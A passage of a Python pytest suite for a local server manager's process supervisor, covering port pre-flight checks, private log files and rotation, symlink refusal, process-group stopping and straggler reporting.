    fired: list[bool] = []

    def stop_inside_the_window(managed_process: ManagedProcess):
        if not fired:
            fired.append(True)
            supervisor.stop(project)
        return real_members(managed_process)

    monkeypatch.setattr(supervisor, "_group_members", stop_inside_the_window)

    assert supervisor.reap_exited() == {}
    assert fired, "the stop never ran inside the window; the test proves nothing"
    assert released == [managed.log_fd], "the descriptor was released twice"


# --------------------------------------------------------------------------
# The pre-flight port check (step 1 of every start)
# --------------------------------------------------------------------------


def test_start_refuses_when_the_effective_port_is_already_bound(
    tmp_path: Path, project: Path
) -> None:
    sup = Supervisor(probe=FakeProbe({8080}), log_dir=tmp_path / "logs")
    write_launcher(project, "exit 0\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    try:
        with pytest.raises(PortAlreadyBound) as caught:
            sup.start(project, name="demo", argv=["./start.sh"], port=8080)
        assert caught.value.port == 8080
    finally:
        sup.close()


@pytest.mark.parametrize(
    ("holders", "expected"),
    [({8080: 4242}, 4242), ({}, None)],
    ids=["named", "unnamed"],
)
def test_the_pre_flight_refusal_carries_the_port_s_holder(
    tmp_path: Path, project: Path, holders: dict[int, int], expected: int | None
) -> None:
    """LWSM-1013: the refusal names who is in the way, from the same snapshot.

    `None` when the snapshot names no holder — a port in `listening` with no
    entry in `holders`.
    """
    sup = Supervisor(probe=FakeProbe({8080}, holders), log_dir=tmp_path / "logs")
    write_launcher(project, "exit 0\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    try:
        with pytest.raises(PortAlreadyBound) as caught:
            sup.start(project, name="demo", argv=["./start.sh"], port=8080)
        assert caught.value.holder == expected
    finally:
        sup.close()


def test_a_start_with_no_known_port_skips_the_pre_flight_check(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """`port is None` means *unknown*, and unknown is not a conflict.

    The same rule the scanner holds: a project whose port could not be read is
    still startable, and the poll classifies it afterwards.
    """

    def asked(sockets: Collection[str] = ()) -> PortSnapshot:
        raise AssertionError("a start with no known port read the port table")

    monkeypatch.setattr(supervisor._probe, "snapshot", asked)
    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert managed.pid > 0
    supervisor.stop(project)


# --------------------------------------------------------------------------
# The per-project log file
# --------------------------------------------------------------------------


@pytest.mark.integration
def test_the_log_receives_merged_output_and_is_private(
    supervisor: Supervisor, project: Path
) -> None:
    write_launcher(project, "echo to-stdout\necho to-stderr >&2\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))

    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    # Waited for, not slept on: stopping straight after the spawn signalled the
    # shell before it had written anything, and the empty log read as a defect
    # in the redirection rather than as the race it was.
    assert wait_until(
        lambda: "to-stderr" in managed.log_path.read_text(encoding="utf-8")
    ), "the launcher's output never reached its log file"
    supervisor.stop(project)

    text = managed.log_path.read_text(encoding="utf-8")
    assert "to-stdout" in text
    assert "to-stderr" in text
    assert stat.S_IMODE(managed.log_path.stat().st_mode) == 0o600
    assert stat.S_IMODE(managed.log_path.parent.stat().st_mode) == 0o700


def test_a_symlink_planted_at_the_log_path_is_refused(
    tmp_path: Path, project: Path
) -> None:
    """`applog.py`'s rule, applied to the per-project logs.

    A symlink at `<project>.log` pointing at `~/.bashrc` would append a hostile
    project's stdout into it. Same defect, different file, so the same
    `O_NOFOLLOW` plus fstat discipline.
    """
    log_dir = tmp_path / "logs"
    sup = Supervisor(probe=FakeProbe(), log_dir=log_dir)
    write_launcher(project, "exit 0\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    try:
        target = tmp_path / "victim"
        target.write_text("", encoding="utf-8")
        log_dir.mkdir(mode=0o700, parents=True, exist_ok=True)
        sup.log_path_for(project, "demo").symlink_to(target)

        with pytest.raises(OSError):
            sup.start(project, name="demo", argv=["./start.sh"], port=None)
        assert target.read_text(encoding="utf-8") == ""
    finally:
        sup.close()


@pytest.mark.integration
def test_the_log_rotates_once_at_the_cap_and_the_child_keeps_writing(
    supervisor: Supervisor, project: Path
) -> None:
    """One rotation, and the running child's writes still land in the live file.

    The child inherits a *duplicate* of our descriptor, so renaming the file
    would leave it writing into an unlinked inode — output that exists nowhere
    a reader can see it. Copy-then-truncate keeps the inode, which is why the
    rotation is shaped that way rather than as a rename.
    """
    # Writing in a loop, not once: a single echo lands before the rotation and
    # ends up in the rotated copy, which would make the "still writing" half of
    # this test assert nothing.
    write_launcher(project, "while true; do echo after-rotation; sleep 0.05; done\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    # Written through our own descriptor so the child is still alive and still
    # holding its own: a file grown after the child started is exactly the case.
    os.pwrite(managed.log_fd, b"x" * (MAX_LOG_BYTES + 1), 0)
    supervisor.rotate_if_needed(project)

    rotated = managed.log_path.with_name(managed.log_path.name + ".1")
    assert rotated.exists()
    # Exactly the cap: this asserted MORE than the cap until LWSM-1401, which
    # was the uncapped whole-file copy review-code 2026-10-08 L01-M1 found.
    assert rotated.stat().st_size == MAX_LOG_BYTES
    assert managed.log_path.stat().st_size < MAX_LOG_BYTES

    assert wait_until(
        lambda: "after-rotation" in managed.log_path.read_text(encoding="utf-8")
    ), "the running child's output did not reach the live log after rotation"
    supervisor.stop(project)


# --------------------------------------------------------------------------
# Stop — the acceptance test and the properties around it
# --------------------------------------------------------------------------


@pytest.mark.integration
def test_a_wrapper_script_and_its_child_are_fully_reaped(
    supervisor: Supervisor, project: Path
) -> None:
    """LWSM-1009's stated acceptance: no orphan holds the port.

    `start.sh` spawns a Python child that binds a port and stays up. Signalling
    only the launcher leaves that child running; signalling the process group
    takes both. The port is the assertion because it is the property the user
    actually has — a Stop that leaves the port bound has not stopped anything.
    """
    port = free_port()
    binding_wrapper(project, port)
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))

    # The real table, or `port_still_bound` is False whatever the stop did.
    probe = PortProbe()
    supervisor._probe = probe
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=port)
    assert wait_until(lambda: probe.snapshot().is_bound(port)), (
        "the fixture never bound its port, so the reaping assertion would be vacuous"
    )
    grandchild = next(
        proc.pid
        for proc in psutil.process_iter()
        if _pgid(proc.pid) == managed.pid and proc.pid != managed.pid
    )

    outcome = supervisor.stop(project)

    assert not outcome.port_still_bound
    assert wait_until(lambda: not probe.snapshot().is_bound(port))
    assert not psutil.pid_exists(grandchild) or not _alive(grandchild)
    assert outcome.exit_code is not None


@pytest.mark.integration
def test_a_start_during_the_stop_sequence_is_refused(
    supervisor: Supervisor, project: Path
) -> None:
    """LWSM-1168 — the counterpart of LWSM-1137's `starting` set.

    `stop()` pops the entry under the lock and then holds nothing for the whole
    grace, kill and reap window. A `start()` arriving inside it finds the
    project in neither `processes` nor `starting`, passes the pre-flight and
    spawns a SECOND child; the old sequence then kills the old group while the
    new one holds the port, and the manager reports its own new server as one
    it did not start.

    The window is HELD OPEN rather than raced for: `_on_wait` fires once per
    turn of the wait loop, which is exactly inside it. Two calls issued back to
    back would serialise on the GIL often enough to pass against broken code.
    """
    write_launcher(
        project,
        """
        trap '' TERM
        echo trap-installed
        while true; do sleep 0.05; done
        """,
    )
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert wait_until(
        lambda: "trap-installed" in managed.log_path.read_text(encoding="utf-8")
    ), "the launcher never reported installing its SIGTERM trap"

    attempts: list[object] = []

    def start_again() -> None:
        if attempts:
            return
        try:
            attempts.append(
                supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
            )
        except AlreadyRunning as exc:
            attempts.append(exc)

    supervisor.stop(project, grace=0.5, _on_wait=start_again)

    assert attempts, "_on_wait never fired, so nothing was tried inside the window"
    assert isinstance(attempts[0], AlreadyRunning), (
        f"a second child was spawned mid-stop: {attempts[0]!r}"
    )


@pytest.mark.integration
def test_is_stopping_is_true_only_inside_the_stop_window(
    supervisor: Supervisor, project: Path
) -> None:
    """The fact the UI gates Start on (LWSM-1191), read from the real registry.

    Neither `running()` nor `exited()` can answer it: `stop()` pops the entry
    before it signals anything, so a stopping project is in neither map. Held
    open at `_on_wait` for the reason the sibling above gives — raced for, the
    window is usually already shut by the time anything looks.

    Before and after are asserted with it, so a mutant that simply returns True
    dies: the reservation has to be released, or the Start button gated on it
    never comes back.
    """
    write_launcher(project, "while true; do sleep 0.05; done")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    assert not supervisor.is_stopping(project), "precondition: nothing is stopping"

    seen: list[bool] = []

    def ask_inside_the_window() -> None:
        seen.append(supervisor.is_stopping(project))

    supervisor.stop(project, grace=0.5, _on_wait=ask_inside_the_window)

    assert seen, "_on_wait never fired, so nothing was asked inside the window"
    assert seen[0] is True
    assert not supervisor.is_stopping(project), (
        "the reservation outlived the stop, so Start would never come back"
    )


@pytest.mark.integration
def test_a_stop_that_raises_still_releases_the_project(
    supervisor: Supervisor, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The reservation is discarded in a `finally`, for LWSM-1137's reason.

    One that only ran on the success path would turn a single failed stop into
    a project that can never be started again this session — and the failure
    would be invisible, since the child really did die.

    `_port_after_stop` is the seam because it runs LAST: the child is already
    signalled and reaped, so the raise leaves nothing behind to warn about.
    """
    write_launcher(project, "while true; do sleep 0.05; done\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    with monkeypatch.context() as patched:
        patched.setattr(Supervisor, "_port_after_stop", lambda self, managed: 1 / 0)
        with pytest.raises(ZeroDivisionError):
            supervisor.stop(project, grace=0.5)

    supervisor.start(project, name="demo", argv=["./start.sh"], port=None)


@pytest.mark.integration
def test_a_stop_during_the_stop_sequence_is_still_idempotent(
    supervisor: Supervisor, project: Path
) -> None:
    """The reservation gates `start()` and nothing else.

    `stop()`'s own contract is that whoever pops owns the sequence and a later
    caller returns an empty outcome — that is what makes it idempotent, and a
    reservation that refused the second caller would break it.
    """
    write_launcher(
        project,
        """
        trap '' TERM
        echo trap-installed
        while true; do sleep 0.05; done
        """,
    )
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert wait_until(
        lambda: "trap-installed" in managed.log_path.read_text(encoding="utf-8")
    ), "the launcher never reported installing its SIGTERM trap"

    seen: list[StopOutcome] = []

    def stop_again() -> None:
        if seen:
            return
        seen.append(supervisor.stop(project, grace=0.1))

    supervisor.stop(project, grace=0.5, _on_wait=stop_again)

    assert seen, "_on_wait never fired"
    assert seen[0] == StopOutcome()


@pytest.mark.integration
def test_a_process_forked_during_the_grace_window_is_still_stopped(
    supervisor: Supervisor, project: Path
) -> None:
    """ADR-0003 calls stopping the whole tree "the single most important
    correctness property of the Stop button".

    The group was enumerated ONCE, before the first SIGTERM. Anything that
    joined it afterwards — a trap handler that respawns, an `npm run dev`
    watcher, a node cluster replacing a worker — was in no list, received
    neither signal, survived holding the port, and `StopOutcome` came back
    clean (LWSM-1204).

    This is not `CLAUDE.md`'s start-race trap, which is about stopping a child
    that has not finished starting. Here the child is fully up — the launcher
    reports its trap installed and is polled until it has — and the new
    process appears strictly during the grace window, in response to the
    SIGTERM itself.
    """
    write_launcher(
        project,
        """
        trap 'sleep 30 & echo $! > respawned.pid; exit 0' TERM
        echo trap-installed
        while true; do sleep 0.05; done
        """,
    )
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert wait_until(
        lambda: "trap-installed" in managed.log_path.read_text(encoding="utf-8")
    ), "the launcher never reported installing its SIGTERM trap"

    # Ends when the launcher does. Long, so a busy machine gives the trap time to
    # run before the SIGKILL.
    outcome = supervisor.stop(project, grace=30)

    marker = project / "respawned.pid"
    assert wait_until(lambda: marker.exists()), "the trap never ran"
    respawned = int(marker.read_text(encoding="utf-8").strip())
    try:
        assert not _alive(respawned), (
            "a process forked into the group during the grace window outlived "
            "the stop, which reported success"
        )
    finally:
        # Never leave it behind: an escaped `sleep 30` is the leak this file's
        # own fixture exists to prevent, and a failing assertion above would
        # otherwise hand one to every later run. Ours by its directory: when the
        # test passes the process is gone and its PID may be anyone's.
        with contextlib.suppress(OSError, psutil.Error):
            stray = psutil.Process(respawned)
            if stray.cwd() == str(project.resolve()):
                stray.kill()
    assert outcome.warning is None


class Unsignallable:
    """A group member that answers every signal with `error`."""

    pid = 4242424

    def __init__(self, error: type[psutil.AccessDenied | psutil.NoSuchProcess]) -> None:
        self.error = error

    def terminate(self) -> None:
        raise self.error(self.pid)

    def kill(self) -> None:
        raise self.error(self.pid)

    def is_running(self) -> bool:
        return False

    def status(self) -> str:
        return "dead"


def _stop_with_a_member(
    supervisor: Supervisor,
    project: Path,
    monkeypatch: pytest.MonkeyPatch,
    member: Unsignallable,
    phase: int,
) -> StopOutcome:
    """Stop a real server whose group also holds `member` in one phase:
    1 is the terminate, 2 the kill."""
    write_launcher(project, "echo up\nwhile true; do sleep 0.05; done")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert wait_until(lambda: "up" in managed.log_path.read_text(encoding="utf-8")), (
        "the launcher never started"
    )
    real = supervisor._group_members
    calls: list[int] = []

    def with_the_member(m):
        calls.append(1)
        # Call 3 is the straggler sweep, which answers honestly either way, so
        # this stays about the SIGNAL rather than about stragglers.
        return [*real(m), member] if len(calls) == phase else real(m)

    monkeypatch.setattr(supervisor, "_group_members", with_the_member)
    outcome = supervisor.stop(project, grace=0.2)
    assert len(calls) == 3, "the stop no longer asks once per phase"
    return outcome


@pytest.mark.integration
@pytest.mark.parametrize("phase", [1, 2], ids=["terminate", "kill"])
def test_a_process_we_could_not_signal_is_named_in_the_outcome(
    supervisor: Supervisor, project: Path, monkeypatch, phase: int
) -> None:
    """`design.md`: "nothing is reported as success that was not verified."

    A `psutil.Error` from `terminate()` or `kill()` was logged at INFO and
    dropped, so a group member the manager is not allowed to signal left
    `StopOutcome` looking exactly like a clean stop (LWSM-1224).

    Injected into ONE phase at a time, which is the whole reason this is
    parametrised. A fake that refuses both signals is reported whichever
    collection survives, so deleting either one alone left the suite green —
    `testing-overrides.md § T9`'s redundant-guard trap, and `CLAUDE.md` records it:
    mutate the whole mechanism, not one line of it.

    `AccessDenied`, not `NoSuchProcess`: a member that exited between the
    enumeration and the signal is the ordinary case, and the sibling test
    below pins that it stays silent.
    """
    member = Unsignallable(psutil.AccessDenied)

    outcome = _stop_with_a_member(supervisor, project, monkeypatch, member, phase)

    assert outcome.warning is not None, "a member we could not signal went unreported"
    assert "4242424" in outcome.warning, outcome.warning


@pytest.mark.integration
@pytest.mark.parametrize("phase", [1, 2], ids=["terminate", "kill"])
def test_a_process_gone_before_its_signal_is_not_reported(
    supervisor: Supervisor, project: Path, monkeypatch, phase: int
) -> None:
    """The ordinary case, and the outcome wanted: a warning for it would come
    with most stops, and stop being read."""
    member = Unsignallable(psutil.NoSuchProcess)

    outcome = _stop_with_a_member(supervisor, project, monkeypatch, member, phase)

    assert outcome.warning is None


def test_the_bound_port_warning_does_not_name_an_owner(
    tmp_path: Path, project: Path
) -> None:
    """It reports what was observed, not whose the port is.

    The message asserted the port was held by "something this manager did not
    start", and nothing here asks the kernel who owns the socket. Since
    LWSM-1204 the honest answer may be a straggler of our own, which the sweep
    reports a line earlier — so one outcome could contradict itself
    (LWSM-1225).

    `design.md` asks for the port to be reported as held by a process the user
    cannot inspect, rather than for an owner to be invented.
    """
    probe = FakeProbe({9999})
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    write_launcher(project, "exit 0\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    try:
        managed = sup.start(project, name="demo", argv=["./start.sh"], port=None)
        managed.port = 9999
        assert wait_until(lambda: not _alive(managed.pid))

        outcome = sup.stop(project)

        assert outcome.port_still_bound
        assert outcome.warning == (
            "demo stopped, but port 9999 is still bound; "
            "nothing was signalled for whatever holds it"
        )
    finally:
        sup.close()


@pytest.mark.integration
def test_a_straggler_the_kill_did_not_reach_is_reported(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """A stop that could not finish the job must say so, not claim success.

    Driven through the `_group_members` seam rather than with a real process,
    because a straggler is by definition something SIGKILL did not remove, and
    SIGKILL cannot be blocked — the only honest way to reach the branch is to
    inject the answer. What is under test is the report, not the enumeration:
    the enumeration has its own test beside this one, with a real child.

    Two mutants found this unmeasured: deleting the report entirely, and
    emitting it when there is nothing to report, both left the suite green.
    """
    write_launcher(project, "echo up\nwhile true; do sleep 0.05; done")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert wait_until(lambda: "up" in managed.log_path.read_text(encoding="utf-8")), (
        "the launcher never started"
    )

    real = supervisor._group_members
    calls: list[int] = []

    def enumerate_with_a_straggler(m):
        calls.append(1)
        members = real(m)
        # The LAST call is the one after the kill wait. Everything before it
        # answers honestly, so the terminate and kill phases are unchanged.
        return members if len(calls) < 3 else [managed.handle]

    monkeypatch.setattr(supervisor, "_group_members", enumerate_with_a_straggler)

    outcome = supervisor.stop(project, grace=0.2)

    assert outcome.warning is not None, "a survivor was found and not reported"
    assert "still running" in outcome.warning, outcome.warning


@pytest.mark.integration
def test_a_straggler_that_survived_the_stop_blocks_the_next_start(
    supervisor: Supervisor, project: Path, monkeypatch
) -> None:
    """known-issue-040: a survivor is kept, not forgotten (LWSM-1321).

    Forgotten, the next Start passed `AlreadyRunning` and spawned a SECOND
    server beside a process that could still hold the port. The straggler is a
    real, live process — injected through `_group_members` for the sibling
    test's reason, but alive, because the rule is about a survivor that is
    still there. Once it is gone, Start works again.
    """
    write_launcher(project, "echo up\nwhile true; do sleep 0.05; done")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    assert wait_until(lambda: "up" in managed.log_path.read_text(encoding="utf-8"))

    straggler = subprocess.Popen(["sleep", "30"], start_new_session=True)
    try:
        real = supervisor._group_members
        calls: list[int] = []

        def enumerate_with_a_straggler(m):
            calls.append(1)
            members = real(m)
            return members if len(calls) < 3 else [psutil.Process(straggler.pid)]

        monkeypatch.setattr(supervisor, "_group_members", enumerate_with_a_straggler)
        supervisor.stop(project, grace=0.2)
        monkeypatch.setattr(supervisor, "_group_members", real)

        with pytest.raises(AlreadyRunning, match="survived"):
            supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

        straggler.kill()
        straggler.wait()
        again = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
        assert again.pid != managed.pid
    finally:
        if straggler.poll() is None:
            straggler.kill()
            straggler.wait()


@pytest.mark.integration
def test_stop_escalates_to_kill_when_sigterm_is_ignored(
    supervisor: Supervisor, project: Path
) -> None:
    write_launcher(
        project,
        """
        trap '' TERM
        echo trap-installed
        while true; do sleep 0.05; done
        """,
    )
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)
    # Waited for, never assumed: `sh` installs the trap a few milliseconds after
    # exec, and a SIGTERM arriving first kills it outright — exit code -15, no
    # escalation, and a test that fails only under load. Seen on a full-suite
    # run 2026-08-14 while passing in isolation.
    assert wait_until(
        lambda: "trap-installed" in managed.log_path.read_text(encoding="utf-8")
    ), "the launcher never reported installing its SIGTERM trap"

    outcome = supervisor.stop(project, grace=0.5)

    assert outcome.killed, "SIGTERM was ignored and nothing escalated"
    assert not _alive(managed.pid)


@pytest.mark.integration
def test_the_managed_child_is_not_reaped_before_the_stop_sequence_ends(
    supervisor: Supervisor, project: Path
) -> None:
    """LWSM-1047's structural half.

    While the sequence runs, the child's PID must still be reserved — a reaped
    PID is one the kernel may reissue, and it is in use here as a process-group
    id. So on every turn of the wait loop after the child has exited, it must
    still be a zombie with `Popen.returncode` still `None`.

    The launcher **exits on SIGTERM rather than ignoring it**: against a child
    that is still running, a premature `poll()` reads `None` anyway, so only
    turns after the child's exit can catch a reap (mutation, 2026-08-14).

    What keeps the loop turning after that exit is **a group member that
    ignores SIGTERM and leaves only when this test lets it**: the test releases
    it once two turns have seen the child exited. The loop cannot end before
    then, so the check below cannot hold vacuously however loaded the machine
    is. The earlier fixture counted turns that happened to fit before the child
    exited, and a loaded machine fitted only one (LWSM-1334, LWSM-1502).
    """
    release = project / "release"
    write_launcher(
        project,
        """
        (trap '' TERM; echo holder-ready
         while [ ! -e release ]; do sleep 0.05; done) &
        trap 'exit 7' TERM
        echo trap-installed
        while true; do sleep 0.05; done
        """,
    )
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    def log_has(*lines: str) -> bool:
        text = managed.log_path.read_text(encoding="utf-8")
        return all(line in text for line in lines)

    assert wait_until(lambda: log_has("trap-installed", "holder-ready")), (
        "the launcher and its holder never reported installing their traps"
    )

    def child_state() -> str:
        try:
            status = psutil.Process(managed.pid).status()
        except psutil.NoSuchProcess:
            return "reaped"
        return "exited" if status == psutil.STATUS_ZOMBIE else "running"

    seen: list[tuple[str, int | None]] = []

    def on_wait() -> None:
        seen.append((child_state(), managed.popen.returncode))
        if sum(state != "running" for state, _ in seen) >= 2:
            release.touch()

    supervisor.stop(project, grace=10.0, _on_wait=on_wait)

    after_exit = [entry for entry in seen if entry[0] != "running"]
    assert len(after_exit) >= 2, (
        f"the wait loop saw the child exited on {len(after_exit)} turn(s); the "
        "holder should have kept it turning until two did"
    )
    assert after_exit == [("exited", None)] * len(after_exit), (
        f"the child was reaped before the stop sequence ended: {after_exit}"
    )
    assert managed.popen.returncode == 7, "the child was never reaped at all"


@pytest.mark.integration
def test_a_port_still_bound_after_the_child_exits_warns_and_signals_nothing(
    tmp_path: Path, project: Path
) -> None:
    """ADR-0003: "the port is still bound" is a reason to warn, never to signal.

    The `or` this replaces fired precisely when our child was already gone and
    something *else* held the port — the everyday `running (wrong port)` case —
    and signalled a PID the kernel was free to have reissued.
    """
    probe = FakeProbe({9999})
    sup = Supervisor(probe=probe, log_dir=tmp_path / "logs")
    write_launcher(project, "exit 0\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    try:
        managed = sup.start(project, name="demo", argv=["./start.sh"], port=None)
        managed.port = 9999
        assert wait_until(lambda: not _alive(managed.pid))

        outcome = sup.stop(project)

        assert outcome.port_still_bound
        assert outcome.warning is not None and "9999" in outcome.warning
        assert not outcome.terminated and not outcome.killed
    finally:
        sup.close()


@pytest.mark.integration
def test_stop_async_runs_off_the_calling_thread(
    supervisor: Supervisor, project: Path
) -> None:
    """A 5-second grace period on the UI thread would freeze the window."""
    write_launcher(project, "exit 0\n")
    supervisor.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    supervisor.start(project, name="demo", argv=["./start.sh"], port=None)

    threads: list[int] = []
    future = supervisor.stop_async(
        project, _on_wait=lambda: threads.append(threading.get_ident())
    )
    outcome = future.result(timeout=30)

    assert outcome is not None
    assert threads and all(ident != threading.get_ident() for ident in threads)


def test_stopping_a_project_that_was_never_started_is_not_an_error(
    supervisor: Supervisor, project: Path
) -> None:
    outcome = supervisor.stop(project)
    assert outcome.exit_code is None
    assert not outcome.terminated and not outcome.killed


@pytest.mark.integration
def test_close_reaps_every_descriptor_and_leaves_the_servers_running(
    tmp_path: Path, project: Path
) -> None:
    """ADR-0003: children are left running on manager exit, by design.

    Servers outlive the window and ADR-0004 lets a later session re-adopt them.
    That is only safe because the output goes to a *file*: a child inheriting a
    pipe would die of SIGPIPE the moment it wrote after we exited.
    """
    sup = Supervisor(probe=FakeProbe(), log_dir=tmp_path / "logs")
    write_launcher(project, "while true; do echo tick; sleep 0.05; done\n")
    sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
    managed = sup.start(project, name="demo", argv=["./start.sh"], port=None)
    try:
        sup.close()

        with pytest.raises(OSError):
            os.fstat(managed.log_fd)
        # Several lines, not one look at the process: a signal sent by `close()`
        # may take a moment to end it, and one line may be under way.
        enough = managed.log_path.stat().st_size + 5 * len("tick\n")
        assert wait_until(lambda: managed.log_path.stat().st_size >= enough), (
            "close() stopped a server it was meant to leave running"
        )
    finally:
        # Not part of the assertion — the fixture cleanup this test opts out of.
        _reap(managed.popen)


# Read at import, before `conftest`'s autouse fixture points both at nothing.
# `systemd-run --user` finds the bus through either; GitHub's runner sets only the
# first.
_REAL_BUS = {
    name: os.environ.get(name)
    for name in ("XDG_RUNTIME_DIR", "DBUS_SESSION_BUS_ADDRESS")
}


def _user_manager_runs_scopes(env: dict[str, str]) -> bool:
    try:
        done = subprocess.run(
            ["systemd-run", "--user", "--scope", "--quiet", "--collect", "--", "true"],
            env=env,
            stdin=subprocess.DEVNULL,
            capture_output=True,
            timeout=10,
            check=False,
        )
    except (OSError, subprocess.TimeoutExpired):
        return False
    return done.returncode == 0


@pytest.fixture
def user_manager_env() -> dict[str, str]:
    """The environment that reaches the user's real systemd, for a test that
    needs it; skips where none answers.

    Asked here and not in a `skipif`, which pytest runs while it collects: every
    run that so much as listed this file put a unit on the real manager
    (LWSM-1703).
    """
    env = dict(os.environ)
    for name, real in _REAL_BUS.items():
        if real is None:
            env.pop(name, None)
        else:
            env[name] = real
    if not _user_manager_runs_scopes(env):
        pytest.skip("no systemd user manager to run units in")
    return env


@pytest.mark.integration
def test_a_server_outlives_a_manager_whose_desktop_unit_ends(
    tmp_path: Path, user_manager_env: dict[str, str]
) -> None:
    """LWSM-1420: quitting the app killed RetroDB, which the app had started.

    The test above holds inside one process and missed it. Plasma runs a
    desktop launch as a transient `app-…@<uuid>.service` with
    `KillMode=control-group`, so when `lwsm` exits systemd kills everything
    left in its cgroup. `start_new_session=True` changes the session, not the
    cgroup. So the manager here runs as the main process of its own transient
    service, starts a server, closes and exits — and the server must still be
    there once systemd has finished with the service.

    This reaches the developer's real user manager, which the suite otherwise
    keeps away from (`conftest.reloads`). A transient unit with `--collect`
    leaves nothing behind once it ends, which is why this one test may. The
    unit gets the user's real runtime folder too, so the manager is told to
    keep its Open link folder in the test's own (LWSM-1703).
    """
    project = tmp_path / "proj"
    project.mkdir()
    (tmp_path / "runtime").mkdir()
    write_launcher(project, "exec sleep 120\n")
    pid_file = tmp_path / "pid"
    manager = tmp_path / "manager.py"
    manager.write_text(
        textwrap.dedent(
            """
            import sys
            from pathlib import Path
            from lwsm import openlink
            from lwsm.ports import PortSnapshot
            from lwsm.stores import TrustStore
            from lwsm.supervisor import Supervisor
            from lwsm.trust import launcher_fingerprint

            class NothingListening:
                def snapshot(self, sockets=()):
                    return PortSnapshot(frozenset())

            work = Path(sys.argv[1])
            project = work / "proj"
            openlink._runtime_root = lambda: work / "runtime"
            sup = Supervisor(
                probe=NothingListening(),
                log_dir=work / "logs",
                trust=TrustStore(work / "trust.json"),
            )
            sup.trust.confirm(project, launcher_fingerprint(project, ("./start.sh",)))
            managed = sup.start(project, name="demo", argv=["./start.sh"], port=None)
            (work / "pid").write_text(str(managed.pid))
            sup.close()
            """
        ),
        encoding="utf-8",
    )

    # `--wait` returns once the service has ended, cgroup kill included, so
    # what is alive afterwards is what the desktop would have left alive.
    # The unit's own output goes to the journal, not to us, so it is sent to
    # a file: without it a failing manager reads as a bare exit status.
    output = tmp_path / "manager.out"
    name = f"lwsm-test-{os.getpid()}-{time.monotonic_ns()}"
    try:
        unit = subprocess.run(
            [
                "systemd-run",
                "--user",
                "--quiet",
                "--collect",
                "--wait",
                f"--unit={name}",
                "-p",
                "KillMode=control-group",
                "-p",
                f"StandardOutput=file:{output}",
                "-p",
                f"StandardError=file:{output}",
                sys.executable,
                str(manager),
                str(tmp_path),
            ],
            env=user_manager_env,
            stdin=subprocess.DEVNULL,
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
    except subprocess.TimeoutExpired:
        # Only our `systemd-run` is gone; the unit it asked for runs on.
        subprocess.run(
            ["systemctl", "--user", "stop", name],
            env=user_manager_env,
            stdin=subprocess.DEVNULL,
            capture_output=True,
            timeout=30,
            check=False,
        )
        raise
    if unit.returncode != 0:
        said = output.read_text(errors="replace") if output.exists() else "(no output)"
        pytest.fail(
            f"the manager unit exited {unit.returncode}\n"
            f"systemd-run: {unit.stderr.strip()}\nmanager:\n{said}"
        )

    pid = int(pid_file.read_text())
    try:
        server = psutil.Process(pid)
        # Ours, by working directory, before anything is said or signalled
        # about it (CLAUDE.md § never kill by pattern).
        alive = server.cwd() == str(project) and _alive(pid)
    except psutil.Error:
        server, alive = None, False
    try:
        assert alive, "the server died with the unit of the manager that started it"
        assert list((tmp_path / "runtime").glob("lwsm/open/*")), (
            "the Open link folder was made in the real runtime folder"
        )
    finally:
        if server is not None and alive:
            server.kill()


SYSTEMD_RUN = "/usr/bin/systemd-run"


def test_a_scope_is_used_when_the_user_manager_can_run_one() -> None:
    """The prefix is exactly what the probe ran, and ends in `--`.

    `--` matters: without it a launcher argv starting with a dash would be read
    as a `systemd-run` option rather than as the command to exec.
    """
    seen: list[list[str]] = []

    def run(argv, **_kwargs):
        seen.append(argv)
        return subprocess.CompletedProcess(argv, 0)

